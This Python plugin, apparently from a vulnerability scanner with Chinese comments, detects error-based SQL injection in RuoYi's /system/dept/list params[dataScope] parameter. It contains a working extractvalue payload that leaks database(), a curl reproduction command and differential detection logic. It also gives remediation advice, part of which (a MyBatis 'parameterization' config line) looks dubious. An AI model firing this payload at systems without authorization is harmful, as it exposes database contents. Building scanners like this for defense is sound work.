"""若依 /system/dept/list 的 params[dataScope] 参数 SQL 报错注入检测（无公开 CVE/CNVD 编号）。"""

# SQL 报错注入（dept）：/system/dept/list 的 params[dataScope] 参数 extractvalue 报错注入
from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult
from core.http import host_of, join_url
from lib.colors import no, ok
from lib.output import emit
from lib.reachability import login_wall_evidence, login_wall_reason
from plugins.base import PluginBase


class SqlInjectDeptPlugin(PluginBase):
    name = "POST型报错注入（dept）"
    # dataScope SQL 注入无公开 CVE/CNVD 编号；CNVD-2021-01931 实为任意文件下载，不能混用
    cve = "N/A"
    severity = "high"
    category = "vuln"
    # 使用共享会话访问 /system/dept/list；没有高权会话时只能得到登录墙响应，不能下 SAFE 结论
    requires_auth = True
    description = "/system/dept/list 的 params[dataScope] 参数拼接 extractvalue 报错注入，泄露 database()"
    fix = "对 dataScope 参数做白名单校验，禁止拼接 SQL，使用参数化查询"
    # D18：修复详情（具体代码 diff + 升级版本）
    fix_detail = (
        "【升级方案】升级 RuoYi 至 4.6.2+（该版本已包含 DataScopeAspect.clearDataScope，修复 params[dataScope] 注入）\n"
        "  git pull https://gitee.com/y_project/RuoYi.git\n"
        "  mvn clean package -Pprod\n"
        "【代码修复】修改 SysDeptMapper.xml，对 dataScope 参数做白名单校验：\n"
        "  - 修改前：${params.dataScope}（直接拼接）\n"
        '  - 修改后：使用 DataScopeUtil.checkDataScope(params.get("dataScope")) 白名单校验\n'
        "【配置加固】在 application.yml 中启用 MyBatis 参数化：\n"
        "  mybatis.configuration.safe-result-handler-enabled: true\n"
        "【WAF 规则】拦截包含 extractvalue/updatexml/concat 的 dataScope 参数\n"
        "【合规】OWASP A03:2021 注入；等保 2.0 8.1.3 输入校验"
    )
    # D24：复现命令（curl）
    reproduce = (
        'curl -X POST "http://target/system/dept/list" \\\n'
        '  -H "Content-Type: application/x-www-form-urlencoded" \\\n'
        '  -H "Accept: application/json" \\\n'
        "  -d 'params[dataScope]=and extractvalue(1, concat(0x7e,(select database()),0x7e))' \\\n"
        '  --cookie ""\n'
        "\n"
        '# 预期响应：HTTP 500 + 响应体含 "XPATH syntax error"（extractvalue 求值报错特征），或差分命中的 "运行时异常"'
    )
    # 版本范围（2026-12-30 实测+源码复核修正）：SysDeptServiceImpl.selectDeptList 带有
    # @DataScope(deptAlias = "d")，因此 DataScopeAspect 会执行；v4.6.2 起（官方修复提交
    # e1cab589f2「修复两处存在SQL注入漏洞问题」）doBefore 先调用 clearDataScope(point) 清空
    # 外部传入的 params[dataScope]，不再进入 SysDeptMapper 的 ${params.dataScope}。
    # 源码边界：v4.6.0 / v4.6.1 的 doBefore 无 clearDataScope，v4.6.2 / v4.7.0 / v4.7.8 / v4.8.0 / v4.8.3 有。
    # 真实 RuoYi 复核（2026-12-30，官方标签源码自编译 + JDK8/MySQL，admin 会话）：
    #   v4.6.0 CONFIRMED；v4.6.1 CONFIRMED；v4.6.2 SAFE；v4.7.8 SAFE；v4.8.0 SAFE；v4.8.3 SAFE
    #   （未认证/旧硬编码 Cookie 均重定向登录页，无 XPATH）。旧注释误以为 @DataScope 在 Controller 上、
    #   声称 4.8.3 仍成立，已按实测纠正；不得在已修复的 4.6.2+ 上执行本检测。
    # v1.6：下界从 4.0 放宽到 3.0 —— RuoYi-Vue（3.x）与单机版（4.x）是**两条并行的版本线**，
    # 不是前后代关系。3.8.9 / 3.9.2 的同一批接口路径实测全部存在：
    #   /prod-api/common/download/resource、/monitor/job/edit、/common/upload、/system/user/list
    # 原 `>=4.0` 把这条线上最常见的分支整片跳过（盲测 v4：R6 3.9.2 与 R7 3.8.9 各有 9 个插件
    # 被 version_matrix 标为 applicable=False，含文件读取/上传/定时任务/SQL 注入）。
    affected_versions = ">=3.0,<4.6.2"
    # D12：CVSS v3.1 + 合规映射
    cvss_vector = "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A03:2021"
    # D7: WAF 绕过支持
    vuln_type = "sqli"
    supports_waf_bypass = True

    def verify(self, target, session):
        """对 /system/dept/list 的 params[dataScope] 参数发起 extractvalue 报错注入探测。

        @param target: 目标站点根 URL
        @param session: 共享 HTTP 会话（SessionManager 管理连接复用）
        @return: ScanResult — 差分判定：注入请求含 'XPATH syntax error'（或差分命中的 '运行时异常' 且无载荷回显）
                 则 CONFIRMED；文案在基线中同样出现、无法归因时 UNKNOWN；无报错特征则 SAFE；网络异常则 UNKNOWN
        """
        host = host_of(target)
        # 原 headers 1:1 保留（含 sec-ch-ua / Sec-Fetch-* / 空 Cookie 等）
        headers = {
            "Host": host,
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept-Language": "zh-CN,zh;q=0.9",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "none",
            "Upgrade-Insecure-Requests": "1",
            "sec-ch-ua": "Chromium;v=122, Not(A:Brand;v=24, Google Chrome;v=122",
            # 关键：使用 close 而非 keep-alive。SessionManager 复用 keep-alive 连接时，
            # 该请求在复用连接上偶发返回 500 空响应体，导致 database() 判定失败（false negative）。
            "Connection": "close",
            "Sec-Fetch-Dest": "document",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36",
            # 不再显式设置 Cookie: ""——那会覆盖 SessionManager 刚登录拿到的会话 Cookie，
            # 把已认证请求退回登录墙（P1-0 修复高权登录后实测：role 命中、dept 被空 Cookie
            # 覆盖成登录页）。需要匿名时由调用方使用 anonymous 会话，而不是在这里清空。
            "sec-ch-ua-mobile": "?0",
            "Sec-Fetch-User": "?1",
            "sec-ch-ua-platform": "Windows",
            # 关键：必须是 application/json 而非 text/html。SQL 报错时若 Accept 为 text/html，
            # Spring Boot 会尝试渲染 HTML 错误视图而失败（返回 500 空响应体），导致 database()
            # 判定失效（false negative）。application/json 让错误以 JSON 返回并含 database() 特征。
            "Accept": "application/json, text/javascript, */*; q=0.01",
            # 关键：只声明客户端确实能解码的编码。requests/urllib3 仅在安装了可选
            # brotli 依赖时才能解 br，缺依赖时会拿到未解码的 brotli 响应体，
            # 导致 inject_text/control_text 不可读、全部报错特征检查静默失效（false negative）。
            # 与 sql_inject_role 保持一致，仅声明 gzip, deflate。
            "Accept-Encoding": "gzip, deflate",
        }
        # 原 data 1:1 保留（含 extractvalue payload，注意此处的空格差异与原脚本一致）
        # extractvalue(1, concat(0x7e, ...)) 注入原理：0x7e（~）使第二参数成为非法 XPath，
        # MySQL 报错时把 database() 子查询结果回显进错误信息，无回显场景也可靠关键词判读
        data = {"params[dataScope]": "and extractvalue(1, concat(0x7e,(select database()),0x7e))"}
        url = join_url(target, "/system/dept/list")
        # 基线对照请求：同一请求、仅去掉注入 payload，用于区分「目标常驻文案」与「注入报错」
        control_data = {"params[dataScope]": ""}
        try:
            control_resp = session.post(url, headers=headers, data=control_data)
            control_text = control_resp.text
            inject_resp = session.post(url, headers=headers, data=data)
            inject_text = inject_resp.text
        except Exception as e:
            emit(no("第二种POST型报错注入（网络异常）"))
            return ScanResult(kind="info", name=self.name, status=STATUS_UNKNOWN, url=url, evidence=str(e))

        # 接口要求登录（401/403）或限流（429）时，本次「没测到」不等于「不存在」：
        # 审计实测（行为级若依靶场）：401 JSON 下原实现直接判 SAFE，等于把未测写成安全。
        for _label, _resp in (("基线", control_resp), ("注入", inject_resp)):
            # 真实若依的登录墙是 302 -> /login（跟随后 200 登录页），不是 401；
            # 命中时本次"没测到"不能写成 SAFE
            _wall = login_wall_reason(_resp)
            if _wall:
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url,
                    evidence=f"{_label}" + login_wall_evidence(_wall, "注入是否存在"),
                )
            # 若依的鉴权失败是 HTTP 200 + {"code":401}，因此状态码与业务码都要看
            _why = f"HTTP {_resp.status_code}" if _resp.status_code in (401, 403, 429) else ""
            _body = (_resp.text or "")[:400]
            if not _why and any(f'"code": {c}' in _body or f'"code":{c}' in _body for c in ("401", "403", "429")):
                _why = "业务码 401/403/429（认证失败）"
            if _why:
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url,
                    evidence=f"{_label}请求被拒绝（{_why}），无法判定注入是否存在",
                )

        # 判定（加固版·差分法）：与 sql_inject_role 同一套规则，详见该插件注释。
        STRONG_SIG = "XPATH syntax error"
        WEAK_SIG = "运行时异常"
        REFLECTION = "extractvalue(1,"

        inj_strong = STRONG_SIG in inject_text
        inj_weak = WEAK_SIG in inject_text
        ctl_strong = STRONG_SIG in control_text
        ctl_weak = WEAK_SIG in control_text

        # 1) 强特征差分命中 → 注入确实被求值
        if inj_strong and not ctl_strong:
            emit(ok("存在第二种POST型报错注入"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                severity=self.severity,
                status=STATUS_CONFIRMED,
                url=url,
                evidence=f"响应含 MySQL extractvalue 求值报错特征（{STRONG_SIG}），且基线请求无此特征",
                fix=self.fix,
            )
        # 2) 强特征基线同样含 → 常驻文案，无法归因
        if inj_strong and ctl_strong:
            emit(no("第二种POST型报错注入：基线已含求值报错文案，无法归因"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=url,
                evidence=f"基线请求与注入请求均含 {STRONG_SIG}，该文案疑似目标常驻内容，需人工复核",
            )
        # 3) 弱特征差分命中且无载荷回显 → 注入导致的异常
        if inj_weak and not ctl_weak and REFLECTION not in inject_text:
            emit(ok("存在第二种POST型报错注入"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                severity=self.severity,
                status=STATUS_CONFIRMED,
                url=url,
                evidence=f"注入请求含 {WEAK_SIG} 而基线请求不含，且无载荷回显",
                fix=self.fix,
            )
        # 4) 弱特征命中但基线同样命中，或响应回显载荷 → 无法区分，保守判 UNKNOWN
        if inj_weak and (ctl_weak or REFLECTION in inject_text):
            emit(no("第二种POST型报错注入：异常文案无法归因，判 UNKNOWN"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=url,
                evidence=(
                    f"注入请求含 {WEAK_SIG}，但"
                    + ("基线请求同样含该文案" if ctl_weak else "响应存在载荷回显")
                    + "，无法区分注入成功与目标常驻错误页，需人工复核",
                ),
            )
        emit(no("不存在其他POST型报错注入"))
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_SAFE,
            url=url,
            evidence="注入后未出现 MySQL 求值报错特征，且基线与注入响应一致",
        )
